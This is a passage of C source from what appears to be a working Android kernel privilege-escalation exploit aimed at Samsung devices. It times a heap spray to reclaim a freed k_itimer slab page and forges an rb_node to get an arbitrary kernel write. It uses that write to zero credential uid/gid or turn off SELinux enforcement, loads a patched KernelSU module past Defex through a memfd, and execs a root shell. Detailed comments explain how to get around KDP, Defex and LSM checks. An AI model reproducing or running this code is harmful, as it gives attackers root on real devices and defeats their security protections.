    unsigned target_alloc_order = 0;
    int target_alloc_cpu = -1;
    int alloc_seen = 0;
    for (int i = 0; i < g_palloc_n; i++)
        if (g_palloc[i].pfn == slab_pfn) {
            alloc_seen = 1;
            target_migratetype = g_palloc[i].migratetype;
            target_alloc_gfp = g_palloc[i].gfp;
            target_alloc_order = g_palloc[i].order;
            target_alloc_cpu = g_palloc[i].cpu;
            break;
        }

    g_slide = slide;
    if (kind == PLANT_SELINUX)
        target = SELINUX_STATE_STATIC + slide - 7;

    /*
     * Build the payload and park the spray threads before the exec gate.
     * The k_itimer slab page can be freed a few milliseconds after the
     * gate, so keep the free-to-wake path to the trace poll instead of
     * thread creation and the first socket allocations.
     */
    unsigned char *payload = malloc(SPRAY_MAX);
    if (!payload) park_forever("payload alloc failed");
    build_nodes(payload, V, A, target, kind);

    ensure_pool();
    ensure_raw();
    start_spray_threads(payload);

    trace_clear();
    {
        int go = pick + 1; /* index the child must arm */

        if (write(pick_p[1], &go, sizeof(go)) != sizeof(go)) {
            close(pick_p[1]);
            stop_spray_threads();
            trace_stop();
            waitpid(T, NULL, 0);
            logf("[-] plant%d gate write failed; aborted before exec\n", tag);
            return;
        }
    }
    close(pick_p[1]);

    siginfo_t si;
    int zombie_seen = 0;
    int burst_started = 0;

    memset(&si, 0, sizeof(si));

    int free_seen = 0, exec_seen = 0;
    unsigned long long free_ts = 0, det_ts = 0, hit_ts = 0, steal_ts = 0;
    unsigned long long steal_pfn = 0, steal_gfp = 0;
    unsigned steal_migratetype = 0;
    unsigned steal_order = 0;
    int free_cpu = -1, hit_cpu = -1, steal_cpu = -1, steal_pid = -1;
    unsigned long long hit_pfn = 0, hit_gfp = 0;
    unsigned hit_order = 0;
    int hit_pid = -1, hit_spray = 0;
    size_t hit_off = 0;
    struct target_alloc pre_alloc[64];
    int pre_n = 0, pre_sel = -1;
    for (int i = 0; i < c; i++) {
        if (EV_SCHED_PROCESS_EXEC &&
            evs[i].type == EV_SCHED_PROCESS_EXEC && evs[i].pid == (int)T)
            exec_seen = 1;
        if (evs[i].type == EV_MM_PAGE_FREE && evs[i].order == 1 &&
            evs[i].pfn == slab_pfn) {
            free_seen = 1;
            free_ts = evs[i].tstamp;
            det_ts = now_ns();
            free_cpu = g_cpu;
        }
    }
    logf("[+] plant%d kind=%d pick=%d V=%#llx A=%#llx target=%#llx pfn=%#llx slab=%#llx slide=%#llx free_seen=%d recs=%d slab_own=%d/%d\n",
           tag, kind, pick + 1, V, A, target, pfn, slab_pfn, slide, free_seen, nrec, slab_own, slab_need);
    logf("[page] target_slab pfn=%#llx alloc_order=%u gfp=%#llx migratetype=%u "
         "cpu=%d alloc_seen=%d own=%d/32\n",
           slab_pfn, target_alloc_order, target_alloc_gfp,
           target_migratetype, target_alloc_cpu, alloc_seen, slab_own);
    /*
     * Tracing has stayed on since the timer window started, so a free that
     * happens while the timer trace is parsed is still recorded.  Poll fast:
     * a freed order-1 page is easy for any other allocation to take.
     */
    /*
     * 5s for slabs whose order-1 alloc is not in this round's trace.
     * Unverified: since the change, 18/18 waits were alloc_seen=1.
     * Re-evaluate if the alloc_seen=0 share rises above ~5%.
     *
     * The PLANT_ZERO writes (loader uid/gid, euid, defex) either see the
     * victim's timer slab free within ~11s or never do: on the first 1.5.5
     * S26 run two attempts waited the full 30s, the third freed at 10.9s and
     * still missed the spray.  Cap that family at 15s so the extra retries
     * below sample more pages instead of stalling on one.
     */
    int wait_ms = kind == PLANT_ZERO ? 15000 :
                  (slab_alloc_seen(slab_pfn) ? 30000 : 5000);
    long t0 = now_ms();
    while (!free_seen && !exec_seen && now_ms() - t0 < wait_ms) {
        for (int cpu = 0; cpu < 8; cpu++) {
            long m = read_fd(g_rawfd[cpu], raw, 32u << 20);
            int k = m > 0 ? parse_events(raw, (size_t)m, evs, 400000) : 0;

            for (int j = 0; j < k; j++) {
                if (EV_SCHED_PROCESS_EXEC &&
                    evs[j].type == EV_SCHED_PROCESS_EXEC &&
                    evs[j].pid == (int)T) {
                    exec_seen = 1;
                    break;
                }
                note_target_alloc(pre_alloc, &pre_n, &evs[j], cpu,
                                  slab_pfn, pfn, V);
                if (evs[j].type == EV_MM_PAGE_FREE && evs[j].order == 1 &&
                    evs[j].pfn == slab_pfn) {
                    free_seen = 1;
                    free_ts = evs[j].tstamp;
                    det_ts = now_ns();
                    free_cpu = cpu;
                    if (!burst_started) {
                        spray_wake();
                        burst_started = 1;
                    }
                }
            }
            if (exec_seen)
                break;
        }
        if (!zombie_seen) {
            siginfo_t z;

            memset(&z, 0, sizeof(z));
            if (waitid(P_PID, (id_t)T, &z, WEXITED | WNOHANG | WNOWAIT) == 0 &&
                z.si_pid == T) {
                si = z;
                zombie_seen = 1;
            }
        }
        if (!free_seen)
            usleep(100);
    }
    if (!free_seen && !exec_seen) {
        for (int cpu = 0; cpu < 8 && !free_seen && !exec_seen; cpu++) {
            long m = read_fd(g_rawfd[cpu], raw, 32u << 20);
            int k = m > 0 ? parse_events(raw, (size_t)m, evs, 400000) : 0;

            for (int j = 0; j < k; j++) {
                if (EV_SCHED_PROCESS_EXEC &&
                    evs[j].type == EV_SCHED_PROCESS_EXEC &&
                    evs[j].pid == (int)T) {
                    exec_seen = 1;
                    break;
                }
                note_target_alloc(pre_alloc, &pre_n, &evs[j], cpu,
                                  slab_pfn, pfn, V);
                if (evs[j].type == EV_MM_PAGE_FREE && evs[j].order == 1 &&
                    evs[j].pfn == slab_pfn) {
                    free_seen = 1;
                    free_ts = evs[j].tstamp;
                    det_ts = now_ns();
                    free_cpu = cpu;
                    if (!burst_started) {
                        spray_wake();
                        burst_started = 1;
                    }
                }
            }
        }
    }
    logf("[free] kind=%d delay_ms=%ld wait_ms=%d alloc_seen=%d own=%d/32 "
         "slide_low=%#llx\n", kind, now_ms() - t0, wait_ms, alloc_seen,
         slab_own, slide & 0xffffffULL);
    if (exec_seen) {
        int st = 0;

        stop_spray_threads();
        trace_stop();
        waitpid(T, &st, 0);
        free(payload);
        logf("[exec] committed (pid=%d status=%d); attempt abandoned "
             "before hit\n", (int)T,
             WIFEXITED(st) ? WEXITSTATUS(st) : -1);
        return;
    }
    if (!zombie_seen && wait_zombie(T, &si) == 0)
        zombie_seen = 1;
    if (!zombie_seen) {
        logf("[-] plant%d no zombie; holding child\n", tag);
        stop_spray_threads();
        trace_stop();
        kill(T, SIGKILL);
        hold_zombie();
        return;
    }
    logf("[+] plant%d target=%d etid=%d zombie code=%d status=%d\n",
           tag, T, etid, si.si_code, si.si_status);
    if (si.si_code != CLD_KILLED) {
        stop_spray_threads();
        trace_stop();
        logf("[-] plant%d reap status not SIGKILL; holding zombie\n", tag);
        hold_zombie();
        return;
    }
    if (free_seen) {
        for (int i = 0; i < pre_n; i++)
            if (pre_alloc[i].ts >= free_ts) {
                pre_sel = i;
                break;
            }
    }
    if (pre_sel >= 0)
        logf("[+] plant%d pre_alloc pfn=%#llx order=%u gfp=%#llx pid=%d\n",
               tag, pre_alloc[pre_sel].pfn, pre_alloc[pre_sel].order,
               pre_alloc[pre_sel].gfp, pre_alloc[pre_sel].pid);
    logf("[+] plant%d free_seen=%d after %ldms\n", tag, free_seen, now_ms() - t0);
    if (!free_seen) {
        stop_spray_threads();
        trace_stop();
        logf("[-] plant%d victim slab not freed; holding zombie\n", tag);
        hold_zombie();
        return;
    }

    if (!burst_started)
        spray_wake();
    long t1 = now_ms();
    int hit = 0, stolen = 0, pre_hit = 0;

    /*
     * The free wait already consumed the trace up to free_ts; the spray's
     * target page may have been allocated in that same read window and only
     * recorded in pre_alloc.  Check those entries before waiting for new
     * trace events, or the hit is missed for the full burst window.
     */
    for (int i = 0; i < pre_n && !hit; i++) {
        struct target_alloc *pe = &pre_alloc[i];
        struct ev e = {
            .type = EV_MM_PAGE_ALLOC,
            .order = pe->order,
            .gfp = pe->gfp,
        };
        size_t off = 0;

        if (pe->ts < free_ts)
            continue;
        if (!is_spray_data_page(&e) || !spray_tid_match(pe->pid))
            continue;
        if (!target_cover(pe->pfn, pe->order, pfn, V, &off))
            continue;
        hit = 1;
        pre_hit = 1;
        hit_ts = pe->ts;
        hit_cpu = pe->cpu;
        hit_pfn = pe->pfn;
        hit_order = pe->order;
        hit_gfp = pe->gfp;
        hit_pid = pe->pid;
        hit_spray = 1;
        hit_off = off;
    }
    if (pre_hit)
        logf("[+] plant%d pre_alloc hit pfn=%#llx order=%u pid=%d off=%zu\n",
             tag, hit_pfn, hit_order, hit_pid, hit_off);

    while (!hit && !stolen && now_ms() - t1 < 3000) {
        for (int cpu = 0; cpu < 8 && !hit; cpu++) {
            long m = read_fd(g_rawfd[cpu], raw, 32u << 20);
            int k = m > 0 ? parse_events(raw, (size_t)m, evs, 400000) : 0;

            for (int j = 0; j < k; j++) {
                if (evs[j].type == EV_MM_PAGE_ALLOC) {
                    /* Keep only target-matching events below. */
                }
                {
                    size_t off = 0;
                    int target_alloc = target_alloc_matches(&evs[j], slab_pfn,
                                                            pfn, V, &off);
                    /*
                     * unix_create1() sets sk_allocation = GFP_KERNEL_ACCOUNT.
                     * alloc_skb_with_frags() adds COMP and NOWARN for order-1+
                     * pages, but its order-0 fallback uses alloc_page(gfp_mask)
                     * without COMP.  The histogram below prints the exact
                     * observed values.
                     */
                    int data_page = is_spray_data_page(&evs[j]);

                    if (target_alloc && data_page &&
                        spray_tid_match(evs[j].pid) &&
                        target_cover(evs[j].pfn, evs[j].order, pfn, V,
                                     &off)) {
                        hit = 1;
                        hit_ts = evs[j].tstamp;
                        hit_cpu = cpu;
                        hit_pfn = evs[j].pfn;
                        hit_order = evs[j].order;
                        hit_gfp = evs[j].gfp;
                        hit_pid = evs[j].pid;
                        hit_spray = spray_tid_match(evs[j].pid);
                        hit_off = off;
                    } else if (target_alloc && !steal_ts &&
                               !(evs[j].pfn == slab_pfn &&
                                 evs[j].order == 1U &&
                                 evs[j].pid == etid) &&
                               !spray_tid_match(evs[j].pid)) {
                        /* A non-spray allocation took the target page. */
                        steal_ts = evs[j].tstamp;
                        steal_pfn = evs[j].pfn;
                        steal_order = evs[j].order;
                        steal_gfp = evs[j].gfp;
                        steal_migratetype = evs[j].migratetype;
                        steal_pid = evs[j].pid;
                        steal_cpu = cpu;
                        stolen = 1;
                        break;
                    }
                }
            }
        }
        if (!hit)
            usleep(50);
    }
    if (diag_free_test_enabled() && hit && (hit_gfp & 0x8ULL) &&
        !(hit_gfp & 0x400000ULL))
        diag_perturb_spray_maps();
    stop_spray_threads();
    unsigned long long join_ts = now_ns();
    int diag_wait_reap = diag_wait_reap_enabled() && hit;
    if (!diag_wait_reap) {
        if (diag_free_scan_enabled() && hit)
            diag_scan_hit_page(raw, evs, pfn, hit_ts, join_ts, join_ts);
        trace_stop();
    }
    for (int cpu = 0; cpu < 8 && !hit; cpu++) {
        long m = read_fd(g_rawfd[cpu], raw, 32u << 20);
        int k = m > 0 ? parse_events(raw, (size_t)m, evs, 400000) : 0;

        for (int j = 0; j < k; j++) {
            size_t off = 0;

            if (is_spray_data_page(&evs[j]) &&
                spray_tid_match(evs[j].pid) &&
                target_cover(evs[j].pfn, evs[j].order, pfn, V, &off)) {
                hit = 1;
                hit_ts = evs[j].tstamp;
                hit_cpu = cpu;
                hit_pfn = evs[j].pfn;
                hit_order = evs[j].order;
                hit_gfp = evs[j].gfp;
                hit_pid = evs[j].pid;
                hit_spray = spray_tid_match(evs[j].pid);
                hit_off = off;
            }
        }
    }
    logf("[+] plant%d timing det_ns=%lld free_ts=%llu free_cpu=%d hit_ts=%llu hit_cpu=%d "
           "dt_ns=%lld hit_pfn=%#llx hit_order=%u hit_gfp=%#llx hit_pid=%d "
           "hit_spray=%d hit_off=%zu steal_ts=%llu steal_cpu=%d steal_pid=%d "
           "steal_pfn=%#llx steal_order=%u steal_gfp=%#llx steal_migratetype=%u\n",
           tag, (long long)(det_ts && free_ts ? det_ts - free_ts : 0),
           free_ts, free_cpu, hit_ts, hit_cpu,
           (long long)(hit_ts && free_ts ? hit_ts - free_ts : 0),
           hit_pfn, hit_order, hit_gfp, hit_pid, hit_spray, hit_off,
           steal_ts, steal_cpu, steal_pid, steal_pfn, steal_order, steal_gfp,
           steal_migratetype);
    logf("[+] plant%d burst hit=%d after %ldms\n", tag, hit, now_ms() - t1);
    if (!hit) {
        logf("[-] plant%d burst missed; holding zombie\n", tag);
        hold_zombie();
        return;
    }

    usleep(1000);
    /* Burst-hit plant: waitpid reaping is part of the write primitive itself.
     * Reaping runs posix_cpu_timers_exit -> timerqueue_del -> rb_erase on the
     * forged rb_node payload A sprayed over V+0x78, which writes parent_color
     * to target. Holding without reaping skips that write (test7 failure:
     * burst hit=1 followed by selinux verify miss enforce=1). Reaped hit
     * zombies are freed cleanly; only the held (g_held) misses/non-SIGKILL
     * zombies need post-bridge a17tclean cleanup before reaping. */
    {
        int st = 0;
        waitpid(T, &st, 0);
        logf("[+] plant%d reaped status=%#x\n", tag, st);
    }
    if (diag_wait_reap) {
        unsigned long long reap_ts = now_ns();

        diag_scan_hit_page(raw, evs, pfn, hit_ts, join_ts, reap_ts);
        trace_stop();
        logf("[diag] diag=1 event=reap join_to_reap_ns=%llu\n",
             reap_ts - join_ts);
    } else if (diag_free_scan_enabled() && hit) {
        logf("[diag] diag=1 event=reap join_to_reap_ns=%llu\n",
             now_ns() - join_ts);
    }
    res->V = V; res->A = V + 0x78; res->slab_pfn = slab_pfn; res->ok = 1;
    free(payload);
}

/* Environment for the re-exec'd child (launcher) and the uid-0 shell. */
static char **cve_child_env(void)
{
    static char *ep[16];
    static char buf[14][512];
    static const char *names[] = {
        "CVE_SO", "CVE_ROOT_SCRIPT", "CVE_KSU_MODE", "CVE_KSU_KO",
        "CVE_KSU_PATCHED", "CVE_KSU_SYMS", "CVE_KREL", "CVE_KSUD",
        "CVE_KSU_FD", "CVE_KSU_MEMFD", "CVE_KSU_STOCK_MEMFD",
        "CVE_KSU_LOG_FD", "CVE_KSU_MANAGER_APPID", "CVE_TCLEAN_MEMFD"
    };
    int n = 0, b = 0;

    ep[n++] = (char *)"PATH=/system/bin:/system/xbin:/data/adb/ksu/bin";
    for (unsigned i = 0; i < sizeof(names) / sizeof(names[0]); i++) {
        const char *v = getenv(names[i]);

        if (!v || !*v)
            continue;
        snprintf(buf[b], sizeof(buf[b]), "%s=%s", names[i], v);
        ep[n++] = buf[b];
        b++;
    }
    ep[n] = (char *)NULL;
    return ep;
}

/*
 * Samsung KDP keeps every committed credential in the hypervisor-owned
 * cred_jar_ro cache, and commit_creds() frees the writable cred_jar object.
 * The only cred that is simultaneously live and writable is bprm->cred,
 * allocated by prepare_exec_creds() before begin_new_exec() and committed at
 * the very end of the exec.  A non-leader thread blocks in de_thread()
 * waiting for the old leader's exit_state; holding that leader at
 * PTRACE_EVENT_EXIT keeps bprm->cred live for as long as the timer plant
 * needs.  The plant then zeroes uid/gid in that object and releasing the
 * leader makes commit_creds() copy uid 0 into cred_jar_ro.
 */
struct evict {
    pid_t pid;
    int etid;
    int tid_r, tgo_w, go_w, st_r;
    int attached;
};

static int g_ev_tid_w = -1;
static int g_ev_tgo_r = -1;

static int ko_memfd_create(void)
{
    int fd = (int)syscall(SYS_memfd_create, "cve98260ko", 0);
    int nfd;

    if (fd < 0) {
        logf("[!] ksu: memfd_create failed errno=%d\n", errno);
        return -1;
    }
    /*
     * The evict child installs its handshake pipes on fd 3 and fd 4 with
     * dup2(), so an inherited memfd below 5 would be silently replaced by
     * the status pipe.  Keep the module image above the reserved ids.
     */
    if (fd < 5) {
        nfd = fcntl(fd, F_DUPFD, 5);
        close(fd);
        if (nfd < 0) {
            logf("[!] ksu: memfd move failed errno=%d\n", errno);
            return -1;
        }
        fd = nfd;
    }
    return fd;
}

/*
 * Copy the freshly patched module into the memfd created before the victim
 * was forked.  The exec thread and the child share the memfd file
 * description, so the child can init_module() from it without touching the
 * path that Defex just denied.
 */
static int memfd_load_to(int fd, const char *path, unsigned long long *size_out,
                         const char *tag)
{
    static char buf[65536];
    unsigned long long off = 0;
    int in, n;

    if (fd < 0)
        return -1;
    in = open(path, O_RDONLY);
    if (in < 0) {
        logf("[!] ksu: %s source open failed errno=%d\n", tag, errno);
        return -1;
    }
    for (;;) {
        ssize_t w;

        n = (int)read(in, buf, sizeof(buf));
        if (n <= 0)
            break;
        w = pwrite(fd, buf, (size_t)n, (off_t)off);
        if (w != n) {
            logf("[!] ksu: %s memfd write failed errno=%d\n", tag, errno);
            close(in);
            return -1;
        }
        off += (unsigned long long)n;
    }
    if (n < 0) {
        logf("[!] ksu: %s source read failed errno=%d\n", tag, errno);
        close(in);
        return -1;
    }
    close(in);
    if (ftruncate(fd, (off_t)off) != 0) {
        logf("[!] ksu: %s memfd truncate failed errno=%d\n", tag, errno);
        return -1;
    }
    if (size_out)
        *size_out = off;
    logf("[ksu] %s memfd=%d image=%llu bytes\n", tag, fd, off);
    return 0;
}

static int ko_memfd_load(const char *path)
{
    return memfd_load_to(g_ko_memfd, path, &g_ko_memfd_size, "patched");
}

/* Create a second image fd above the reserved ids for the stock-module probe. */
static int ko_memfd_create_above(int lowest)
{
    int fd = (int)syscall(SYS_memfd_create, "cve98260stock", 0);
    int nfd;

    if (fd < 0) {
        logf("[!] ksu: stock memfd_create failed errno=%d\n", errno);
        return -1;
    }
    if (fd < lowest) {
        nfd = fcntl(fd, F_DUPFD, lowest);
        close(fd);
        if (nfd < 0) {
            logf("[!] ksu: stock memfd move failed errno=%d\n", errno);
            return -1;
        }
        fd = nfd;
    }
    return fd;
}

/*
 * Patch the module before the victim fork.  In 1.5.4 ko_patch() ran after
 * evict_stall() had already released the exec thread, so the descriptor
 * opened by evict_exec_pass_ko() referred to the previous boot's
 * ksu-patched.ko: ko_patch() replaces the file with rename(), leaving the
 * old inode behind the fd.  That image carries absolute symbol addresses
 * for a different KASLR slide and must never reach finit_module().  Doing
 * the patch here makes the exec thread's open fresh by construction, and
 * the unlink makes a failed patch fail closed instead of falling back to a
 * stale file.
 */
static int ksu_prepare_module(void)
{
    size_t size, off = 0;
    const char *flavor = getenv("RMGU_FLAVOR");
    const unsigned char *src;
    uintptr_t bstart, bend;

    if (flavor && strcmp(flavor, "kernelsu") == 0) {
        bstart = (uintptr_t)bridge_kernelsu_start;
        bend = (uintptr_t)bridge_kernelsu_end;
    } else if (flavor && strcmp(flavor, "kernelsu-next") == 0) {
        bstart = (uintptr_t)bridge_kernelsu_next_start;
        bend = (uintptr_t)bridge_kernelsu_next_end;
    } else if (flavor && strcmp(flavor, "resukisu") == 0) {
        bstart = (uintptr_t)bridge_resukisu_start;
        bend = (uintptr_t)bridge_resukisu_end;
    } else if (flavor && strcmp(flavor, "kowsu") == 0) {
        bstart = (uintptr_t)bridge_kowsu_start;
        bend = (uintptr_t)bridge_kowsu_end;
    } else if (flavor && strcmp(flavor, "sukisu") == 0) {
        bstart = (uintptr_t)bridge_sukisu_start;
        bend = (uintptr_t)bridge_sukisu_end;
    } else {
        logf("[-] Unsupported RMGU_FLAVOR for A17 bridge selection: %s\n",
             flavor ? flavor : "(null)");
        return -1;
    }
    src = (const unsigned char *)bstart;

    if (bend <= bstart) {
        logf("[-] RMGU bridge image is empty\n");
        return -1;
    }
    size = (size_t)(bend - bstart);
    if (size < 4096 || size > (4u << 20) ||
        src[0] != 0x7f || src[1] != 'E' || src[2] != 'L' || src[3] != 'F') {
        logf("[-] RMGU bridge image has invalid ELF header/size %zu\n", size);
        return -1;
    }
    if (g_ko_memfd < 0) {
        logf("[-] RMGU bridge memfd was not created\n");
        return -1;
    }
    while (off < size) {
        ssize_t w = pwrite(g_ko_memfd, src + off, size - off, (off_t)off);
        if (w < 0 && errno == EINTR)
            continue;
        if (w <= 0) {
            logf("[-] RMGU bridge memfd write failed at %zu errno=%d\n", off, errno);
            return -1;
        }
        off += (size_t)w;
    }
    if (ftruncate(g_ko_memfd, (off_t)size) != 0) {
        logf("[-] RMGU bridge memfd truncate failed errno=%d\n", errno);
        return -1;
    }
    g_ko_memfd_size = (unsigned long long)size;

    /* Also stage the A17-only zombie CPU timerqueue cleanup module into its own
     * pre-fork memfd (fd >= 5, non-CLOEXEC). Non-fatal to the bridge: if absent,
     * post-bridge reaping is refused and holders park as before. */
    {
        size_t tsize = (size_t)((uintptr_t)tclean_end - (uintptr_t)tclean_start);
        size_t toff = 0;
        int ok = (tsize >= 4096 && tsize < (4u << 20) &&
                  tclean_start[0] == 0x7f && tclean_start[1] == 'E' &&
                  tclean_start[2] == 'L' && tclean_start[3] == 'F');

        g_tc_memfd = ok ? ko_memfd_create() : -1;
        while (ok && toff < tsize) {
            ssize_t w = pwrite(g_tc_memfd, tclean_start + toff, tsize - toff, (off_t)toff);

            if (w < 0 && errno == EINTR)
                continue;
            if (w <= 0)
                ok = 0;
            else
                toff += (size_t)w;
        }
        if (ok && ftruncate(g_tc_memfd, (off_t)tsize) != 0)
            ok = 0;
        if (!ok) {
            if (g_tc_memfd >= 0)
                close(g_tc_memfd);
            g_tc_memfd = -1;
            g_tc_memfd_size = 0;
            logf("[!] a17tclean memfd staging failed; post-bridge zombie cleanup disabled\n");
        } else {
            g_tc_memfd_size = (unsigned long long)tsize;
            logf("[a17clean] staged a17tclean.ko memfd=%d size=%zu\n", g_tc_memfd, tsize);
        }
    }
    unsetenv("CVE_KSU_PATCHED");
    unsetenv("CVE_KSU_FD");
    unsetenv("CVE_KSU_STOCK_MEMFD");
    logf("[ksu] staged RMGU android13-5.15 bridge (%s) memfd=%d size=%zu\n",
         flavor, g_ko_memfd, size);
    return 0;
}

/*
 * Open the patched module in the exec thread, before execve(), and pass the
 * descriptor to the child through CVE_KSU_FD.  This thread still carries the
 * shell creds the file was created with, so the open happens before the
 * child's planted root creds exist; an LSM that denies the open for the
 * post-exec credential state therefore cannot see it.  The descriptor is
 * deliberately not O_CLOEXEC so the child inherits it across the exec and
 * calls finit_module() without its own open().  Ids 0-4 are reserved (3/4
 * are the handshake pipes), so move the descriptor above them.  The patch
 * now runs before this thread is released, so the path and the descriptor
 * must agree; the inode check rejects any leftover race.
 *
 * The memfd image from the parent is exported too.  It lets the child fall
 * back to init_module() when even this open or the module-file hook denies
 * finit_module().
 */
static void evict_exec_pass_ko(void)
{
    const char *ko = getenv("CVE_KSU_PATCHED");
    char nbuf[24];
    int fd;
    struct stat fst, pst;

    if (g_ko_memfd >= 0) {
        snprintf(nbuf, sizeof(nbuf), "%d", g_ko_memfd);
        if (setenv("CVE_KSU_MEMFD", nbuf, 1) == 0)
            logf("[+] evict: memfd=%d (%llu bytes) handed to child\n",
                 g_ko_memfd, g_ko_memfd_size);
    }
    if (g_tc_memfd >= 0) {
        snprintf(nbuf, sizeof(nbuf), "%d", g_tc_memfd);
        (void)setenv("CVE_TCLEAN_MEMFD", nbuf, 1);
    }
    if (!ko || !*ko)
        return;
    fd = open(ko, O_RDONLY);
    if (fd < 0) {
        logf("[!] evict: exec open %s failed errno=%d\n", ko, errno);
        return;
    }
    if (fstat(fd, &fst) != 0) {
        logf("[!] evict: module fd fstat failed errno=%d\n", errno);
        close(fd);
        return;
    }
    if (stat(ko, &pst) != 0) {
        logf("[!] evict: module path stat failed errno=%d\n", errno);
        close(fd);
        return;
    }
    if (fst.st_dev != pst.st_dev || fst.st_ino != pst.st_ino ||
        fst.st_size != pst.st_size || fst.st_size <= 0) {
        logf("[!] evict: module fd not the fresh image "
             "(fd dev/ino/size=%llu/%llu/%llu path=%llu/%llu/%llu); "
             "using memfd\n",
             (unsigned long long)fst.st_dev, (unsigned long long)fst.st_ino,
             (unsigned long long)fst.st_size,
             (unsigned long long)pst.st_dev, (unsigned long long)pst.st_ino,
             (unsigned long long)pst.st_size);
        close(fd);
        return;
    }
    if (fd < 5) {
        int nfd = fcntl(fd, F_DUPFD, 5);

        close(fd);
        if (nfd < 0) {
            logf("[!] evict: exec fd move failed errno=%d\n", errno);
            return;
        }
        fd = nfd;
    }
    snprintf(nbuf, sizeof(nbuf), "%d", fd);
    if (setenv("CVE_KSU_FD", nbuf, 1) != 0) {
        logf("[!] evict: exec setenv failed errno=%d\n", errno);
        close(fd);
        return;
    }
    logf("[+] evict: module fd=%d size=%llu mtime=%lld handed to child\n",
         fd, (unsigned long long)fst.st_size, (long long)fst.st_mtime);
}

/*
 * A breadcrumb file the exec'd child can fsync before every loader call.
 * 1.5.6/1.5.7 died inside the loader with the child's stdout writes still in
 * the page cache, so the panic/reboot lost every step the child had printed.
 * This descriptor is opened with the pre-plant shell creds, just like the
 * module descriptors, and is appended (so no shared-offset races).
 */
static void child_log_open(void)
{
    const char *ko = getenv("CVE_KSU_PATCHED");
    char path[256], nbuf[24], *slash;
    int fd, nfd;

    if (!ko || !*ko || strlen(ko) >= sizeof(path) - 12)
        return;
    strcpy(path, ko);
    slash = strrchr(path, '/');
    if (!slash)
        return;
    strcpy(slash + 1, "child.log");
    fd = open(path, O_WRONLY | O_CREAT | O_TRUNC | O_APPEND, 0666);
    if (fd < 0) {
        logf("[!] evict: child log open failed errno=%d\n", errno);
        return;
    }
    nfd = fcntl(fd, F_DUPFD, 16);
    close(fd);
    if (nfd < 0) {
        logf("[!] evict: child log fd move failed errno=%d\n", errno);
        return;
    }
    snprintf(nbuf, sizeof(nbuf), "%d", nfd);
    if (setenv("CVE_KSU_LOG_FD", nbuf, 1) == 0)
        logf("[+] evict: child log fd=%d (%s)\n", nfd, path);
    else
        close(nfd);
}

static void *evict_exec_thread(void *x)
{
    char c;
    int tid = (int)syscall(SYS_gettid);

    pin(g_cpu);
    prctl(PR_SET_NAME, "evcred", 0, 0, 0);
    if (write(g_ev_tid_w, &tid, sizeof(tid)) != sizeof(tid))
        _exit(140);
    if (read(g_ev_tgo_r, &c, 1) != 1)
        _exit(141);
    close(g_ev_tgo_r);
    g_ev_tgo_r = -1;
    child_log_open();
    evict_exec_pass_ko();
    {
        char *const av[] = { (char *)"/proc/self/exe", (char *)"wait",
                             (char *)((long)x ? "shell" : "verify"), NULL };

        execve("/proc/self/exe", av, cve_child_env());
    }
    _exit(142);
}

static void evict_close_fds(struct evict *ev)
{
    if (ev->tid_r >= 0) { close(ev->tid_r); ev->tid_r = -1; }
    if (ev->tgo_w >= 0) { close(ev->tgo_w); ev->tgo_w = -1; }
    if (ev->go_w >= 0) { close(ev->go_w); ev->go_w = -1; }
    if (ev->st_r >= 0) { close(ev->st_r); ev->st_r = -1; }
}

static void evict_abort(struct evict *ev)
{
    if (ev->tgo_w >= 0) {
        (void)write(ev->tgo_w, "x", 1);
        close(ev->tgo_w);
        ev->tgo_w = -1;
    }
    if (ev->pid > 0) {
        if (ev->attached) {
            (void)ptrace(PTRACE_DETACH, ev->pid, 0, 0);
            ev->attached = 0;
        }
        (void)kill(ev->pid, SIGKILL);
        (void)waitpid(ev->pid, NULL, 0);
        ev->pid = -1;
    }
    evict_close_fds(ev);
}

static int evict_start(struct evict *ev, int shell_mode)
{
    int tid[2], tgo[2], go[2], st[2];
    pid_t X;
    pthread_t th;
    int stt = 0;

    memset(ev, 0, sizeof(*ev));
    ev->pid = -1;
    ev->tid_r = ev->tgo_w = ev->go_w = ev->st_r = -1;
    if (pipe(tid) || pipe(tgo) || pipe(go) || pipe(st)) {
        logf("[-] evict: pipe failed\n");
        return -1;
    }
    X = fork();
    if (X < 0) {
        logf("[-] evict: fork failed\n");
        return -1;
    }
    if (X == 0) {
        int g2, s2;

        close(tid[0]); close(tgo[1]); close(go[1]); close(st[0]);
        g2 = fcntl(go[0], F_DUPFD, 20);
        s2 = fcntl(st[1], F_DUPFD, 20);
        if (g2 < 0 || s2 < 0)
            _exit(143);
        close(go[0]); close(st[1]);
        if (dup2(g2, 3) != 3 || dup2(s2, 4) != 4)
            _exit(143);
        close(g2); close(s2);
        g_ev_tid_w = tid[1];
        g_ev_tgo_r = tgo[0];
        if (pthread_create(&th, NULL, evict_exec_thread,
                           (void *)(long)shell_mode))
            _exit(144);
        for (;;)
            pause();
    }
    close(tid[1]); close(tgo[0]); close(go[0]); close(st[1]);
    ev->pid = X;
    ev->tid_r = tid[0];
    ev->tgo_w = tgo[1];
    ev->go_w = go[1];
    ev->st_r = st[0];
    if (read(ev->tid_r, &ev->etid, sizeof(ev->etid)) != sizeof(ev->etid)) {
        logf("[-] evict: no thread id\n");
        evict_abort(ev);
        return -1;
    }
    logf("[+] evict pid=%d etid=%d\n", X, ev->etid);

    usleep(20000);
    if (ptrace(PTRACE_ATTACH, X, 0, 0) < 0) {
        logf("[-] evict: attach failed errno=%d\n", errno);
        evict_abort(ev);
        return -1;
    }
    ev->attached = 1;
    if (waitpid(X, &stt, 0) != X || !WIFSTOPPED(stt)) {
        logf("[-] evict: attach status=%#x\n", stt);
        evict_abort(ev);
        return -1;
    }
    if (ptrace(PTRACE_SETOPTIONS, X, 0, PTRACE_O_TRACEEXIT) < 0 ||
        ptrace(PTRACE_CONT, X, 0, 0) < 0) {
        logf("[-] evict: ptrace setup failed errno=%d\n", errno);
        evict_abort(ev);
        return -1;
    }
    return 0;
}

static void dump_task_state(pid_t pid, int tid, const char *tag)
{
    char path[80], line[192];
    char state[32] = "?", sigpnd[32] = "?", shdpnd[32] = "?", tracer[16] = "?";
    int threads = -1;
    FILE *f;

    snprintf(path, sizeof(path), "/proc/%d/task/%d/status", pid, tid);
    f = fopen(path, "r");
    if (!f) {
        logf("[diag] %s: tid %d gone errno=%d\n", tag, tid, errno);
        return;
    }
    while (fgets(line, sizeof(line), f)) {
        if (!strncmp(line, "State:", 6))
            (void)sscanf(line + 6, " %31s", state);
        else if (!strncmp(line, "SigPnd:", 7))
            (void)sscanf(line + 7, " %31s", sigpnd);
        else if (!strncmp(line, "ShdPnd:", 7))
            (void)sscanf(line + 7, " %31s", shdpnd);
